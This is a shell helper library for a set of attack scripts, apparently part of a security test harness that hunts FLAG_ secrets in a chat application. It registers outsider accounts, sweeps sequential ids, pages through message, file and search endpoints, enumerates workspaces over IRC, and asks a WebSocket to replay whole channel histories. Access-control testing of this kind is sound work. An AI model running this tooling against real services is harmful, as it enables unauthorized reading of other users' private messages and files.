# Shared helpers for every attack. Each attack loads this with ". ./_lib.sh".
# This file is not an attack and is never run by itself.
#
# What is in here:
#   outsider            register a brand-new account, print its token
#   api TOKEN M PATH [JSON]   one API call, prints the response body and a newline
#   pages TOKEN PATH    GET a paginated list and follow next_cursor
#   harvest KIND        read API responses on stdin, print the ids found in them
#   recon TOKEN         everything a stranger can list (used only to find ids)
#   channel_ids / message_ids / file_ids / user_ids / slugs   candidate targets
#   flags               keep only the FLAG_ secrets from whatever is piped in
: "${APP_URL:?set APP_URL, e.g. http://localhost:9000}"
APP_URL=${APP_URL%/}

# Ids are discovered from the API where possible. Apps that use small integer
# ids are also swept from 1 to N (channels, users, files) and 1 to M (messages).
N=${N:-80}
M=${M:-300}
T=${T:-4}                      # seconds allowed per request

# Discovery is repeated by several helpers, so its results are kept for the
# life of one attack script in private temp files (removed on exit).
RT_TMP=$(mktemp -d)
trap 'find "$RT_TMP" -maxdepth 1 -type f -name "rt_*" -delete; rmdir "$RT_TMP" 2>/dev/null' EXIT
# cached NAME COMMAND...: run COMMAND once per script, reuse its output after.
cached(){ local f="$RT_TMP/rt_$(printf '%s' "$1" | tr -c 'A-Za-z0-9' _)"; shift
          [ -f "$f" ] || "$@" > "$f"; cat "$f"; }

# forget: drop the cached discovery, for attacks that look again after they
# changed what their account may see.
forget(){ find "$RT_TMP" -maxdepth 1 -type f -name "rt_*" ! -name rt_slow -delete; }

# outsider: sign up a fresh account that has joined nothing and print its token.
outsider(){
  local u="rt$(date +%s)$RANDOM$RANDOM"
  curl -s --max-time "$T" "$APP_URL/api/auth/register" -H 'Content-Type: application/json' \
    -d "{\"username\":\"$u\",\"password\":\"Rt-$RANDOM-$RANDOM-pw\",\"display_name\":\"Visitor\"}" \
    | python3 -c 'import sys,json
try: print(json.load(sys.stdin).get("token",""))
except Exception: print("")'
}

# api TOKEN METHOD PATH [JSON-BODY]: one request as that user. An empty TOKEN
# sends no Authorization header at all.
api(){
  local t=$1 m=$2 p=$3 d=${4-} wait=$T
  # An app that hangs would cost T seconds on every request. After 12 requests
  # that got no answer in time, the rest of this script waits 1 second each,
  # and after 45 it stops sending requests.
  local slow; slow=$(wc -l 2>/dev/null < "$RT_TMP/rt_slow" || echo 0)
  [ "${slow:-0}" -ge 45 ] && { echo; return; }
  [ "${slow:-0}" -ge 12 ] && wait=1
  local a=(-s --max-time "$wait" -X "$m" "$APP_URL$p")
  [ -n "$t" ] && a+=(-H "Authorization: Bearer $t")
  [ -n "$d" ] && a+=(-H 'Content-Type: application/json' -d "$d")
  curl "${a[@]}"; [ $? = 28 ] && echo x >> "$RT_TMP/rt_slow"; echo
}

# pages TOKEN PATH: GET a list endpoint with the largest page size and keep
# following next_cursor, so secrets beyond the first page are also returned.
pages(){
  local t=$1 p=$2 sep='?' cur='' out i
  case "$p" in *\?*) sep='&';; esac
  for i in 1 2 3 4 5 6 7 8; do
    out=$(api "$t" GET "$p${sep}limit=200$cur")
    case "$out" in *next_cursor*) ;; *) [ "$i" = 1 ] && out=$(api "$t" GET "$p");; esac
    printf '%s\n' "$out"
    cur=$(printf '%s' "$out" | python3 -c 'import sys,json,urllib.parse
try:
    c=json.loads(sys.stdin.read()).get("next_cursor")
    print("&cursor="+urllib.parse.quote(str(c),safe="") if c else "")
except Exception: print("")')
    [ -z "$cur" ] && break
  done
}

# harvest KIND: read API responses (one JSON document per line) and print the
# ids of that KIND found anywhere inside them. KIND is one of
# channel, message, file, user, slug, workspace.
harvest(){
  python3 -c '
import sys, json
kind = sys.argv[1]
OWN = {  # an "id" belongs to KIND when its object sits under one of these keys
  "channel":   {"channel", "channels", "general_channel", "dms", "dm"},
  "message":   {"message", "messages", "results", "replies", "parent", "pins"},
  "file":      {"file", "files"},
  "user":      {"user", "users", "members", "author", "invited_user"},
  "workspace": {"workspace", "workspaces"},
}
REF = {  # keys whose value is itself an id of KIND
  "channel":   {"channel_id", "channel_ids", "dm_channel_id"},
  "message":   {"message_id", "parent_id", "message_ids"},
  "file":      {"file_id", "file_ids"},
  "user":      {"user_id", "author_id", "owner_id", "uploader_id", "pinned_by",
                "user_ids", "member_user_ids", "mentions", "created_by"},
  "workspace": {"workspace_id"},
}
found = []
def add(v):
    if isinstance(v, (str, int)) and not isinstance(v, bool) and str(v) != "":
        found.append(str(v))
    elif isinstance(v, list):
        for x in v: add(x)
def walk(o, parent=""):
    if isinstance(o, dict):
        if kind == "slug":
            add(o.get("slug")); add(o.get("workspace_slug"))
        else:
            if parent in OWN[kind]: add(o.get("id"))
            for k, v in o.items():
                if k in REF[kind]: add(v)
        for k, v in o.items(): walk(v, k)
    elif isinstance(o, list):
        for x in o: walk(x, parent)
for line in sys.stdin:
    line = line.strip()
    if not line: continue
    try: walk(json.loads(line))
    except Exception: pass
seen = set()
for x in found:
    if x not in seen:
        seen.add(x); print(x)
' "$1"
}

# irc_lines TOKEN: log in to the IRC gateway with the token and print what the
# server sends for LIST. Channel names look like "#<workspace-slug>/<channel>",
# so LIST also tells a stranger which workspaces exist.
irc_lines(){
  python3 - "$APP_URL" "${IRC_PORT:-6667}" "$1" <<'PY'
import socket, sys, time, urllib.parse
host = urllib.parse.urlparse(sys.argv[1]).hostname or "127.0.0.1"
try:
    s = socket.create_connection((host, int(sys.argv[2])), timeout=3)
    n = "rt%d" % (time.time() * 1000 % 10**8)
    s.sendall(("PASS %s\r\nNICK %s\r\nUSER %s 0 * :%s\r\nLIST\r\n" % (sys.argv[3], n, n, n)).encode())
    s.settimeout(1.5); buf = b""
    end = time.time() + 4
    while time.time() < end:
        try:
            d = s.recv(65536)
            if not d: break
            buf += d
            if b" 323 " in buf: break
        except socket.timeout: break
    s.close(); print(buf.decode("utf-8", "replace"))
except Exception: pass
PY
}

# slugs TOKEN: workspace slugs a stranger can learn (workspace lists, any
# response that carries a slug, and the IRC channel list).
slugs(){ cached "slugs$1" _slugs "$1"; }
_slugs(){
  local i
  { api "$1" GET /api/workspaces
    api "$1" GET "/api/workspaces?all=1"
    for i in $(seq 1 "$N"); do api "$1" GET "/api/workspaces/$i"; done
  } | harvest slug
  irc_lines "$1" | grep -ao '#[a-z0-9-]\{2,32\}/' | tr -d '#/'
}

# recon TOKEN: everything this account can list without joining anything.
# Attacks read ids out of it; they do not treat it as a leak by itself.
recon(){ cached "recon$1" _recon "$1"; }
_recon(){
  local t=$1 s i
  api "$t" GET /api/workspaces
  for i in $(seq 1 "$N"); do api "$t" GET "/api/users/$i"; done
  for s in $(slugs "$t" | sort -u); do
    api "$t" GET "/api/workspaces/$s?include_archived=1"
    api "$t" GET "/api/workspaces/$s/members"
    api "$t" GET "/api/workspaces/$s/channels"
  done
  api "$t" GET "/api/search?q=FLAG&limit=200"
  api "$t" GET "/api/search?q=a&limit=200"
  api "$t" GET /api/channels
  api "$t" GET /api/dms
}

# Candidate ids: what recon found, plus the integer sweep.
channel_ids(){ { recon "$1" | harvest channel; seq 1 "$N"; } | awk '!s[$0]++'; }
user_ids(){    { recon "$1" | harvest user;    seq 1 "$N"; } | awk '!s[$0]++'; }
workspace_slugs(){ slugs "$1" | awk '!s[$0]++'; }

# message_ids TOKEN: ids seen in any channel listing this account can read, plus 1..M.
message_ids(){ cached "mids$1" _message_ids "$1"; }
_message_ids(){
  local t=$1 c
  { for c in $(channel_ids "$t"); do api "$t" GET "/api/channels/$c/messages?limit=200"; done | harvest message
    seq 1 "$M"; } | awk '!s[$0]++'
}

# flags: keep only the FLAG_ secrets, one per line, no duplicates.
flags(){ grep -ao 'FLAG_[A-Za-z0-9_]*' | sort -u; }

# read_channel TOKEN CHANNEL: every page of a channel's messages and pins.
read_channel(){ pages "$1" "/api/channels/$2/messages"; pages "$1" "/api/channels/$2/pins"; }

# sweep_all TOKEN: read through every route that returns message or file text
# (messages, pins, thread replies, search, files, WebSocket replay) for every
# channel and message id. Used after an attack has changed what TOKEN may see.
sweep_all(){
  local t=$1 c m f chs
  chs=$(channel_ids "$t")
  for c in $chs; do read_channel "$t" "$c"; done | tee "$RT_TMP/rt_sweep"
  for m in $( { harvest message < "$RT_TMP/rt_sweep"; message_ids "$t"; } | awk '!s[$0]++'); do
    api "$t" GET "/api/messages/$m/replies?limit=200"
  done
  pages "$t" "/api/search?q=FLAG"
  for f in $( { harvest file < "$RT_TMP/rt_sweep"; seq 1 30; } | awk '!s[$0]++'); do
    api "$t" GET "/api/files/$f"; api "$t" GET "/api/files/$f/download"
  done
  ws_dump "$t" $chs
}

# join_open_workspaces TOKEN: do what any new user is allowed to do, join the
# public channels. On an open workspace this makes the account a normal member.
join_open_workspaces(){ local c; for c in $(channel_ids "$1"); do api "$1" POST "/api/channels/$c/join" >/dev/null; done; }

# my_id TOKEN: the caller's own user id.
my_id(){ api "$1" GET /api/auth/me | python3 -c 'import sys,json
try: print(json.load(sys.stdin)["user"]["id"])
except Exception: print("")'; }

# jid VALUE: quote an id for JSON (integers stay bare, anything else is a string).
jid(){ case "$1" in ''|*[!0-9]*) printf '"%s"' "$1";; *) printf '%s' "$1";; esac; }

# ws_dump TOKEN ID...: open one WebSocket as TOKEN, and for every channel id
# send "subscribe" and then "resume" from event 0, which asks the server to
# replay the channel's whole event history. Prints every frame received.
ws_dump(){
  python3 - "$APP_URL" "$@" <<'PY'
import base64, json, os, socket, struct, sys, time, urllib.parse
u = urllib.parse.urlparse(sys.argv[1]); token = sys.argv[2]; ids = sys.argv[3:]
def frame(text):                      # client frames must be masked
    b = text.encode(); m = os.urandom(4); n = len(b)
    h = bytes([0x81, 0x80 | n]) if n < 126 else bytes([0x81, 0x80 | 126]) + struct.pack(">H", n)
    return h + m + bytes(c ^ m[i % 4] for i, c in enumerate(b))
try:
    s = socket.create_connection((u.hostname, u.port or 80), timeout=4)
    key = base64.b64encode(os.urandom(16)).decode()
    s.sendall(("GET /api/ws?token=%s HTTP/1.1\r\nHost: %s\r\nUpgrade: websocket\r\n"
               "Connection: Upgrade\r\nSec-WebSocket-Key: %s\r\nSec-WebSocket-Version: 13\r\n\r\n"
               % (urllib.parse.quote(token), u.netloc, key)).encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        d = s.recv(4096)
        if not d: break
        buf += d
    head, _, buf = buf.partition(b"\r\n\r\n")
    if b" 101 " not in head.split(b"\r\n")[0] + b" ":
        sys.exit(0)                   # handshake refused: nothing to read
    for i in ids:
        cid = int(i) if i.isdigit() else i
        s.sendall(frame(json.dumps({"type": "subscribe", "channel_id": cid})))
        s.sendall(frame(json.dumps({"type": "resume", "channel_id": cid, "since_event_id": 0})))
    s.settimeout(1.0); end = time.time() + 6; quiet = 0
    while time.time() < end and quiet < 2:
        try:
            d = s.recv(65536)
            if not d: break
            buf += d; quiet = 0
        except socket.timeout:
            quiet += 1
    # frames are not parsed one by one: the payloads are plain text, so the raw
    # bytes already contain any secret the server sent.
    sys.stdout.write(buf.decode("utf-8", "replace") + "\n")
except Exception:
    pass
PY
}
